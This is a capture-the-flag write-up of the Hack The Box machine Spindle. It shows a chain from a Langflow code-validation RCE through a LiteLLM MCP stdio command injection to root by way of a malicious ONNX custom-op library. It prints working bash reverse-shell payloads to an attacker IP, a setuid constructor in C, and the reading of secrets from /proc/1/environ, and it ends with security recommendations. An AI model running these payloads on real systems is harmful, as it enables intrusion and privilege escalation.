# Hack The Box — Spindle
<img width="1143" height="214" alt="image" src="https://github.com/user-attachments/assets/383ee7df-34d2-4dec-99e4-15b6654dfbc0" />

## 1. Overview

- **Platform:** Hack The Box
- **Operating System:** Linux
- **Difficulty:** Easy
- **Status:** Finished
- **Target:** `spindle.htb`

## 2. About

Spindle is a Linux machine that focuses on vulnerabilities in modern AI infrastructure. The attack path involves multiple interconnected components, including Langflow, LiteLLM, MCP (Model Context Protocol), Docker, and ONNX Runtime.

The initial foothold is obtained by exploiting a vulnerability in Langflow to execute code inside its container. Further enumeration reveals an internal LiteLLM service accessible through the Docker network. A vulnerable MCP connection-testing endpoint allows command execution through LiteLLM, providing access to the host as the `litellm` user.

For privilege escalation, the investigation focuses on an ONNX model-loading service running with root privileges. The model package is writable by `litellm`, while a systemd path unit monitors changes to its manifest.

The machine demonstrates how weaknesses across several AI-related services and system configurations can be chained together.

## 3. Reconnaissance

### 3.1 Port Scanning

I started by scanning the target to identify open ports and the services running on them.

**Command:**

```bash
sudo nmap -sS -sV 10.129.3.89
```

**Results:**

| Port | Service | Version |
|---|---|---|
| 22/tcp | SSH | OpenSSH 10.2p1 Ubuntu |
| 80/tcp | HTTP | nginx 1.28.3 |

The scan revealed two open ports:

- **Port 22 — SSH:** Provides remote command-line access.
- **Port 80 — HTTP:** Hosts the web application and represents the main initial attack surface.

Since the HTTP service was accessible, I decided to investigate the web application first.

## 4. Initial Access — Langflow

### 4.1 Identifying Langflow

I inspected the web application and discovered that it was running Langflow.

Langflow is a visual development platform that allows users to build AI applications and workflows by connecting different components.

To identify the installed version, I queried its version endpoint:

**Command:**

```bash
curl -s http://spindle.htb/api/v1/version
```

**Result:**

```json
{
  "version": "1.10.0",
  "main_version": "1.10.0",
  "package": "Langflow"
}
```

The application was running Langflow version 1.10.0.

I investigated the available vulnerabilities affecting this version and identified the vulnerability referenced in my notes as **CVE-2026-9198**.

### 4.2 Obtaining an Access Token

The next step was to investigate the application's authentication mechanisms.

I discovered the following endpoint:

```http
GET /api/v1/auto_login
```

I queried it using:

```bash
curl -s http://spindle.htb/api/v1/auto_login
```

The endpoint returned an access token.

This token allowed me to interact with authenticated API endpoints without going through the normal login process.

I stored the returned token in an environment variable for subsequent requests:

```bash
export TOKEN="YOUR_ACCESS_TOKEN"
```

### 4.3 Exploiting the Code Validation Endpoint

While exploring Langflow's API, I found an endpoint called:

```http
POST /api/v1/validate/code
```

At first, its purpose seemed harmless: validating Python code and checking for syntax or import errors.

However, further investigation showed that the endpoint could execute attacker-controlled Python code on the server.

This changed the nature of the vulnerability: instead of simply validating code, the endpoint provided a path to **Remote Code Execution (RCE)**.

### 4.4 Obtaining a Reverse Shell

Since the endpoint could execute code, I decided to establish a reverse shell to interact with the application environment.

A reverse shell allows the target machine to initiate a connection back to my Kali machine, providing a remote command-line session.

I prepared the Python payload, encoded it in Base64, and placed it inside a JSON request.

I then sent the request to the validation endpoint using the access token:

```bash
curl -s -X POST http://spindle.htb/api/v1/validate/code \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d @payload.json
```

At the same time, I started a listener on Kali:

```bash
nc -lvnp 4444
```

The connection provided an initial shell inside the Langflow environment.

**Important:** At this stage, I was inside the Docker container, not yet on the underlying host.

## 5. Container Enumeration

After obtaining a shell, I started exploring the environment to understand its structure and identify possible ways to reach the host.

### 5.1 Discovering the User Configuration

I searched for the application's user ID:

```bash
grep -R -n "user_id" . 2>/dev/null
```

I found a `config.json` file containing a user ID.

I also discovered a secret key stored in the application directory.

These findings helped me understand the application's internal configuration, although they did not immediately provide host access.

### 5.2 Discovering the MCP Configuration

During enumeration, I found an MCP configuration file:

```bash
cat _mcp_servers_0c092d99-8d9f-482e-90a3-dc9cef10de3a.json
```

Its contents revealed an MCP server configuration:

```json
{
  "mcpServers": {
    "lf-starter_project": {
      "command": "uvx",
      "args": [
        "mcp-proxy",
        "--transport",
        "streamablehttp",
        "http://localhost:7860/api/v1/mcp/project/PROJECT_ID/streamable"
      ]
    }
  }
}
```

This was an interesting discovery because it showed that the application was configured to communicate with an MCP service.

### What is MCP?

Model Context Protocol (MCP) is a protocol that allows AI applications to communicate with external tools and services.

An MCP server can expose tools that allow an application to interact with resources such as files, databases, and other services.

In this configuration:

- `command` specifies the program used to launch the MCP client or proxy process.
- `args` contains the arguments passed to that program.
- The URL identifies the MCP endpoint.

This discovery made me investigate how the application handled MCP connections and whether another internal service was involved.

### 5.3 Discovering the SQLite Database

I searched for SQLite database files:

```bash
find /app /home /root /tmp -name "*.db" 2>/dev/null
```

I found:

```text
/app/.venv/lib/python3.14/site-packages/langflow/langflow.db
```

I inspected the database and discovered tables related to users, API keys, variables, flows, and authentication.

This helped me understand how Langflow stored application data.

### 5.4 Investigating Stored Credentials

One interesting table was `variable`, which contained an encrypted OpenAI API key.

Earlier, I had discovered the application's `secret_key` in its configuration files. Since Fernet uses a secret key for symmetric encryption and decryption, I attempted to use the discovered key to decrypt the stored API key.

However, the attempt did not produce a usable credential. I kept encountering invalid-token errors when trying to use the recovered value.

This suggested that the stored API key was not the credential I needed, or that the discovered secret key was not the correct key for decrypting that particular value. I therefore treated this as a dead end and continued exploring other attack paths.

I then investigated the environment of the container's initial process:

```bash
tr '\0' '\n' < /proc/1/environ
```

This revealed an environment variable named `OPENAI_API_KEY`.

The value was accepted by the internal LiteLLM proxy.

**Important distinction:** The encrypted credential stored in the SQLite database and the key exposed through the process environment were not the same value.

### 5.5 Discovering LiteLLM

I noticed that Langflow was configured to communicate with an internal API at:

```text
http://172.17.0.1:4000/v1
```

This address was particularly interesting.

In a Docker environment, `172.17.0.1` commonly represents the Docker bridge gateway. It can provide a route from a container to services running on the host.

I tested the internal API:

```bash
curl -i http://172.17.0.1:4000/
```

I also queried its model endpoint:

```bash
curl -s \
  -H "Authorization: Bearer $LITELLM_KEY" \
  http://172.17.0.1:4000/v1/models
```

The response revealed an available model named:

```text
internal-knowledge
```

This confirmed that LiteLLM was running behind the internal gateway.

### Understanding the Architecture

At this point, I understood the relationship between the services:

1. Langflow provides the visual interface for building AI workflows.
2. LiteLLM acts as an API proxy between applications and language models.
3. Langflow communicates with LiteLLM through the internal network.
4. LiteLLM is a separate service that may run outside the Langflow container.

This was important because I had initially assumed that all the processes I discovered belonged to the same container.

I now had a potential route to investigate the underlying host.

## 6. Moving from the Container to the Host

### 6.1 Investigating LiteLLM's MCP Functionality

After discovering LiteLLM, I investigated its MCP-related functionality.

The relevant endpoint was:

``http
 POST http://172.17.0.1:4000/mcp-rest/test/connection \


This endpoint was designed to test connections to MCP servers.

Normally, the endpoint should start or connect to the intended MCP server using the supplied configuration.

However, the command and arguments supplied through the connection configuration were not adequately restricted.

I identified this as the command-execution vulnerability referenced in my notes as **CVE-2026-42271**.

### 6.2 Understanding the Vulnerability

The important detail was the `stdio` transport.

With this transport, the application launches a local process and communicates with it through standard input and output.

The configuration includes:

- A command to execute.
- Arguments passed to that command.
- The selected transport.

The problem was that the endpoint trusted user-controlled command configuration instead of restricting it to approved MCP server programs.

Consequently, the functionality intended to start an MCP server could be abused to execute another command.

### 6.3 Obtaining Access as litellm

I used the internal LiteLLM endpoint with the credential discovered earlier(the same OPENAI_API_KEY found earlier).

The request was sent to:

curl -s -X POST http://172.17.0.1:4000/mcp-rest/test/connection \
  -H "Authorization: Bearer sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872" \
  -H "Content-Type: application/json" \
  -d '{
    "transport": "stdio",
    "command": "bash",
    "args": ["-c", "bash -i >& /dev/tcp/10.10.14.241/4445 0>&1"]
  }'


The configuration used the `stdio` transport and a command that established a reverse connection to my Kali machine.

I started another listener on Kali:

```bash
nc -lvnp 4445
```

The connection succeeded, and I obtained a shell as:

```text
litellm
```

### 6.4 Confirming Host Access

I verified the shell using:

```bash
whoami
hostname
pwd
```

The shell showed that I was running as the `litellm` user.

This was an important milestone: I had moved beyond the original Langflow container and obtained a foothold on the host.

I then searched for the user flag:

```bash
cd /home/litellm
ls -la
cat user.txt
```

This confirmed successful user-level access.

## 7. Privilege Escalation — ONNX Custom Operator Injection

After obtaining access as `litellm`, I continued enumerating the host to identify privileged services and writable resources.

### 7.1 Discovering the ONNX Model Loader

During enumeration, I discovered a model-loading pipeline under:

```text
/opt/spindle/model-loader/
```

It contained files such as:

```text
load_model.py
model_server.py
load-model.sh
venv/
```

The pipeline used ONNX Runtime to load and execute machine-learning models.

ONNX (Open Neural Network Exchange) is a format used to represent machine-learning models so they can be executed by compatible runtimes.

I inspected `load_model.py` to understand how the model was loaded.

### 7.2 Understanding the Model Loader

The loader read a manifest file:

```text
/var/lib/spindle/models/current/manifest.json
```

The manifest contained information about the model, including its format, model file, input values, and custom operators.

An important part of the loader was the following logic:

```python
for relative in manifest.get("custom_ops", []):
    library = (PACKAGE / relative).resolve()

    if not inside(library):
        raise SystemExit("custom op path escapes package")

    options.register_custom_ops_library(str(library))
```

This code reads the `custom_ops` list from the manifest and registers each listed shared library with ONNX Runtime.

The `inside()` check ensures that the resolved library path stays inside the model package.

However, this does not establish that the library itself is trusted.

That distinction became important during the privilege-escalation investigation.

### 7.3 Discovering the Permissions Misconfiguration

I inspected the model package:

```bash
ls -la /var/lib/spindle/models/current/
```

I discovered that the files in the model package were owned by:

```text
litellm:litellm
```

This meant that my current account could modify the model package, including its manifest.

I then investigated the systemd configuration.

The model server service was configured to run as root:

```ini
[Service]
Type=simple
User=root
ExecStart=/opt/spindle/model-loader/venv/bin/python3 /opt/spindle/model-loader/model_server.py
```

I also found a systemd path unit:

```ini
[Path]
PathChanged=/var/lib/spindle/models/current/manifest.json
Unit=spindle-model-loader.service
```

This unit monitored the manifest file and triggered another service when it changed.

The corresponding loader service restarted the model server:

```ini
[Service]
Type=oneshot
ExecStart=/bin/systemctl restart spindle-model-server.service
```

### 7.4 Understanding the Privilege Escalation Chain

These configurations revealed a dangerous trust relationship:

1. The `litellm` user could modify the model package.
2. The systemd path unit monitored the package's manifest.
3. A manifest change triggered the loader service.
4. The model server restarted as root.
5. The root model server read the modified manifest.
6. The loader registered the shared libraries listed under `custom_ops`.

This meant that a lower-privileged user could influence which native libraries a root process attempted to load.

### 7.5 Understanding the Shared Library

A shared library is a compiled binary that another program can load into its own process.

On Linux, shared libraries commonly use the `.so` extension.

The C compiler can create a shared library using:

```bash
gcc -shared -fPIC -o hack.so hack.c
```

Here:

- `-shared` tells GCC to create a shared library.
- `-fPIC` generates position-independent code so the library can be loaded at different memory addresses.
- `-o hack.so` specifies the output filename.
- `hack.c` is the original C source file.

The library contained a constructor function:

```c
__attribute__((constructor))
void pwn() {
    setuid(0);
    setgid(0);
    system("bash -c 'bash -i >& /dev/tcp/<YOUR_IP>/4446 0>&1' &");
}
```

The `constructor` attribute tells the compiler to arrange for the function to run automatically when the shared library is loaded.

This is important because the function does not need to be called as an ONNX operator to execute its constructor.

The dynamic loader processes constructor functions as part of loading the library.

### 7.6 Updating the Manifest

The manifest contained a `custom_ops` field.

The investigation involved changing this field to reference the shared library in the model package.

For example, if the library is named `hack.so`, the manifest must refer to:

```json
"custom_ops": [
    "hack.so"
]
```
Obtaining Root Access

I created a custom shared library and configured the model manifest to reference it.

The library was then loaded through the model-loading pipeline when the root model server restarted.

This allowed my code to execute in the context of the privileged process.

Result: I successfully obtained a root shell on Spindle.

I verified my privileges and accessed the root directory:

cd /root
ls -la

The directory contained:

root.txt

I retrieved the root flag:

cat /root/root.txt

<badge color="success">Root access confirmed</badge>
## 8. Troubleshooting Notes

During the investigation, I encountered several issues that helped me understand the environment better.

### 8.1 Nano Did Not Work

When I tried to use Nano, I received:

```text
Standard input is not a terminal
```

Checking the terminal returned:

```text
not a tty
```

This happened because the reverse shell did not provide a proper interactive terminal.

I therefore used my Kali machine to prepare files and transferred them to Spindle using a temporary HTTP server.

### 8.2 Transferring Files from Kali

On Kali, I started a simple HTTP server:

```bash
python3 -m http.server 8000
```

On Spindle, I downloaded the source file:

```bash
wget http://KALI_IP:8000/hack.c
```

This allowed me to transfer the source file without needing an interactive text editor on the target.




## 9. Lessons Learned

### 9.1 Understanding AI Infrastructure

This machine helped me understand how modern AI applications can be composed of multiple independent services.

Langflow, LiteLLM, MCP, and ONNX Runtime each have different responsibilities.

Understanding how these components communicate was essential to discovering the attack path.

### 9.2 Understanding Docker Networking

I learned that a container does not necessarily represent the entire application environment.

Internal network addresses, gateways, environment variables, and exposed services can reveal connections to applications running outside the container.

### 9.3 Understanding MCP Security

MCP connection configuration is security-sensitive.

Allowing an application to accept arbitrary commands or executable paths through a connection-testing endpoint can turn a feature intended for integration testing into a command-execution vulnerability.

### 9.4 Understanding Linux and systemd

The privilege-escalation investigation demonstrated why it is important to examine:

- Systemd services and path units.
- Service execution privileges.
- File and directory ownership.
- Writable configuration files.
- The behavior of privileged processes that consume user-controlled data.

### 9.5 Understanding ONNX Custom Operators

I learned that custom operator libraries are native shared libraries loaded by ONNX Runtime.

The library-loading process can execute constructor functions automatically, independently of whether the model later invokes a particular operator.

This makes the trustworthiness of custom operator libraries especially important.

## 10. Security Recommendations

**Langflow**

- Keep Langflow updated.
- Enforce authentication and authorization on sensitive API endpoints.
- Never execute untrusted code during validation.
- Restrict access to administrative functionality.

**LiteLLM and MCP**

- Validate and restrict executable commands.
- Allow only approved MCP server configurations.
- Avoid exposing connection-testing endpoints to untrusted users.
- Protect API credentials and restrict their privileges.

**Docker and Internal Services**

- Apply network segmentation.
- Avoid exposing unnecessary internal services.
- Use separate credentials for separate components.
- Do not assume that container isolation alone protects the host.

**ONNX and systemd**

- Do not allow untrusted users to modify model packages loaded by privileged services.
- Verify the integrity and origin of custom operator libraries.
- Run model-loading processes with the minimum required privileges.
- Avoid triggering privileged services directly from untrusted configuration changes.

## 11. Conclusion

Spindle demonstrates how vulnerabilities in interconnected AI services can create a path from an exposed web application to the underlying Linux host.

The initial Langflow vulnerability provided code execution inside the container. Further enumeration revealed the internal LiteLLM service, whose MCP connection-testing functionality provided another execution path and access to the host as `litellm`.

The final privilege-escalation investigation focused on an ONNX model-loading pipeline and a systemd configuration that allowed a lower-privileged user to influence libraries loaded by a root process.

The most important lesson I took from this machine is that understanding the architecture and trust relationships between services is just as important as identifying individual vulnerabilities.
